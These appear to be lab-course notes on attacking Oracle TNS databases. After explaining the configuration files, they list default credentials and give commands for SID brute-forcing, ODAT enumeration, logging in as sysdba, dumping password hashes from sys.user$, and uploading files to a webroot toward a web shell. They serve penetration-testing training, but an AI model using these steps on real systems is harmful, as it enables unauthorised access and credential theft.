- The `Oracle Transparent Network Substrate` (`TNS`) server is a communication protocol that facilitates communication between Oracle databases and applications over networks.
- TNS supports various networking protocols between Oracle databases and client applications, such as `IPX/SPX` and `TCP/IP` protocol stacks.
- Its built-in encryption mechanism ensures the security of data transmitted, making it an ideal solution for enterprise environments where data security is paramount.
- TNS has been updated to support newer technologies, including `IPv6` and `SSL/TLS` encryption.
- Furthermore, it enables encryption between client and server communication through an additional layer of security over the TCP/IP protocol layer.

### Default Configuration

1. The listener listens for incoming connections on the `TCP/1521` port.
2. The TNS listener is configured to support various network protocols, including `TCP/IP`, `UDP`, `IPX/SPX`, and `AppleTalk`.
3. By default, Oracle TNS can be remotely managed in `Oracle 8i`/`9i` but not in Oracle 10g/11g.
4. The listener will only accept connections from authorized hosts and perform basic authentication using a combination of hostnames, IP addresses, and usernames and passwords.
5. The listener will use Oracle Net Services to encrypt the communication between the client and the server.
6. The configuration files for Oracle TNS are called `tnsnames.ora` and `listener.ora` and are typically located in the `$ORACLE_HOME/network/admin` directory.
7. Oracle 9 has a default password, `CHANGE_ON_INSTALL`, whereas Oracle 10 has no default password set.
8. The Oracle DBSNMP service also uses a default password, `dbsnmp` that we should remember when we come across this one.
9. Many organizations still use the `finger` service together with Oracle, which can put Oracle's service at risk and make it vulnerable when we have the required knowledge of a home directory.
10. Each database or service has a unique entry in the [tnsnames.ora](https://docs.oracle.com/cd/E11882_01/network.112/e10835/tnsnames.htm#NETRF007) file, containing the necessary information for clients to connect to the service like `name of the service, network location of the service, database or service name the clients should use when connecting etc.' 

#### Tnsnames.ora

```txt
ORCL =
  (DESCRIPTION =
    (ADDRESS_LIST =
      (ADDRESS = (PROTOCOL = TCP)(HOST = 10.129.11.102)(PORT = 1521))
    )
    (CONNECT_DATA =
      (SERVER = DEDICATED)
      (SERVICE_NAME = orcl)
    )
  )
```

Here we can see a service called `ORCL`, which is listening on port `TCP/1521` on the IP address `10.129.11.102`.

11. On the other hand, the `listener.ora` file is a server-side configuration file that defines the listener process's properties and parameters.

#### Listener.ora

```txt
SID_LIST_LISTENER =
  (SID_LIST =
    (SID_DESC =
      (SID_NAME = PDB1)
      (ORACLE_HOME = C:\oracle\product\19.0.0\dbhome_1)
      (GLOBAL_DBNAME = PDB1)
      (SID_DIRECTORY_LIST =
        (SID_DIRECTORY =
          (DIRECTORY_TYPE = TNS_ADMIN)
          (DIRECTORY = C:\oracle\product\19.0.0\dbhome_1\network\admin)
        )
      )
    )
  )

LISTENER =
  (DESCRIPTION_LIST =
    (DESCRIPTION =
      (ADDRESS = (PROTOCOL = TCP)(HOST = orcl.inlanefreight.htb)(PORT = 1521))
      (ADDRESS = (PROTOCOL = IPC)(KEY = EXTPROC1521))
    )
  )

ADR_BASE_LISTENER = C:\oracle
```

13. In short, the client-side Oracle Net Services software uses the `tnsnames.ora` file to resolve service names to network addresses, while the listener process uses the `listener.ora` file to determine the services it should listen to and the behaviour of the listener.
14. Oracle databases can be protected by using so-called PL/SQL Exclusion List (`PlsqlExclusionList`).
15. **PlsqlExclusionList**:- is a user-created text file that needs to be placed in `$ORACLE_HOME/sqldeveloper` directory, and it contains the names of PL/SQL packages or types that should be excluded from execution.
16. Once the PL/SQL Exclusion List file is created, it can be loaded into the database instance. It serves as a blacklist that cannot be accessed through the Oracle Application Server.

|**Setting**|**Description**|
|---|---|
|`DESCRIPTION`|A descriptor that provides a name for the database and its connection type.|
|`ADDRESS`|The network address of the database, which includes the hostname and port number.|
|`PROTOCOL`|The network protocol used for communication with the server|
|`PORT`|The port number used for communication with the server|
|`CONNECT_DATA`|Specifies the attributes of the connection, such as the service name or SID, protocol, and database instance identifier.|
|`INSTANCE_NAME`|The name of the database instance the client wants to connect.|
|`SERVICE_NAME`|The name of the service that the client wants to connect to.|
|`SERVER`|The type of server used for the database connection, such as dedicated or shared.|
|`USER`|The username used to authenticate with the database server.|
|`PASSWORD`|The password used to authenticate with the database server.|
|`SECURITY`|The type of security for the connection.|
|`VALIDATE_CERT`|Whether to validate the certificate using SSL/TLS.|
|`SSL_VERSION`|The version of SSL/TLS to use for the connection.|
|`CONNECT_TIMEOUT`|The time limit in seconds for the client to establish a connection to the database.|
|`RECEIVE_TIMEOUT`|The time limit in seconds for the client to receive a response from the database.|
|`SEND_TIMEOUT`|The time limit in seconds for the client to send a request to the database.|
|`SQLNET.EXPIRE_TIME`|The time limit in seconds for the client to detect a connection has failed.|
|`TRACE_LEVEL`|The level of tracing for the database connection.|
|`TRACE_DIRECTORY`|The directory where the trace files are stored.|
|`TRACE_FILE_NAME`|The name of the trace file.|
|`LOG_FILE`|The file where the log information is stored.|
#### ODAT 

- Oracle Database Attacking Tool (`ODAT`) is an open-source penetration testing tool written in Python and designed to enumerate and exploit vulnerabilities in Oracle databases. 
- It can be used to identify and exploit various security flaws in Oracle databases, including SQL injection, remote code execution, and privilege escalation.

#### NMAP

**Syntax**:- `sudo nmap -p1521 <Target IP> --open`

17. In Oracle RDBMS, a System Identifier (`SID`) is a unique name that identifies a particular database instance.
18. It can have multiple instances, each with its own System ID. An instance is a set of processes and memory structures that interact to manage the database's data.
19. When a client connects to an Oracle database, it specifies the database's `SID` along with its connection string.
20. The client uses this SID to identify which database instance it wants to connect to. Suppose the client does not specify a SID. Then, the default value defined in the `tnsnames.ora` file is used.

#### NMAP - SID Bruteforcing

`sudo nmap -p1521 -sV 10.129.204.235 --open --script oracle-sid-brute`

21. We can use the `odat.py` tool to perform a variety of scans to enumerate and gather information about the Oracle database services and its components.
22. Those scans can retrieve database names, versions, running processes, user accounts, vulnerabilities, misconfigurations, etc.

**ODAT Syntax**:- `./odat.py all -s <Target IP>`


#### SQLplus - Log In

**Syntax**:- `sqlplus < User/password>@<Target IP>/XE`

**Note**:- If you come across the following error `sqlplus: error while loading shared libraries: libsqlplus.so: cannot open shared object file: No such file or directory`, please execute the below.

`sudo sh -c "echo /usr/lib/oracle/12.2/client64/lib > /etc/ld.so.conf.d/oracle-instantclient.conf";sudo ldconfig`

There are many [SQLplus commands](https://docs.oracle.com/cd/E11882_01/server.112/e41085/sqlqraa001.htm#SQLQR985) that we can use to enumerate the database manually. Some of them are listed below:- 


##### Oracle RDBMS - Interaction

`SQL> select table_name from all_tables;`

##### Oracle RDBMS - Database Enumeration

Here, the user `scott` has no administrative privileges. However, we can try using this account to log in as the System Database Admin (`sysdba`), giving us higher privileges.

`sqlplus scott/tiger@<Target IP>/XE as sysdba`

##### Oracle RDBMS - Extract Password Hashes

`SQL> select name, password from sys.user$;`

##### Oracle RDBMS - File Upload

Another option is to upload a web shell to the target. However, this requires the server to run a web server, and we need to know the exact location of the root directory for the webserver. Or we can use the default paths:- 


```
echo "Oracle File Ipload Test" > testing.txt

./odat.py utlfile -s 10.129.204.235 -d XE -U scott -P tiger --sysdba --putFile C:\\inetpub\\wwwroot testing.txt ./testing.txt
````

Finally, we can test if the file upload approach worked with `curl`. Therefore, we will use a `GET http://<IP>` request, or we can visit via browser.

`curl -X GET http://10.129.204.235/testing.txt`

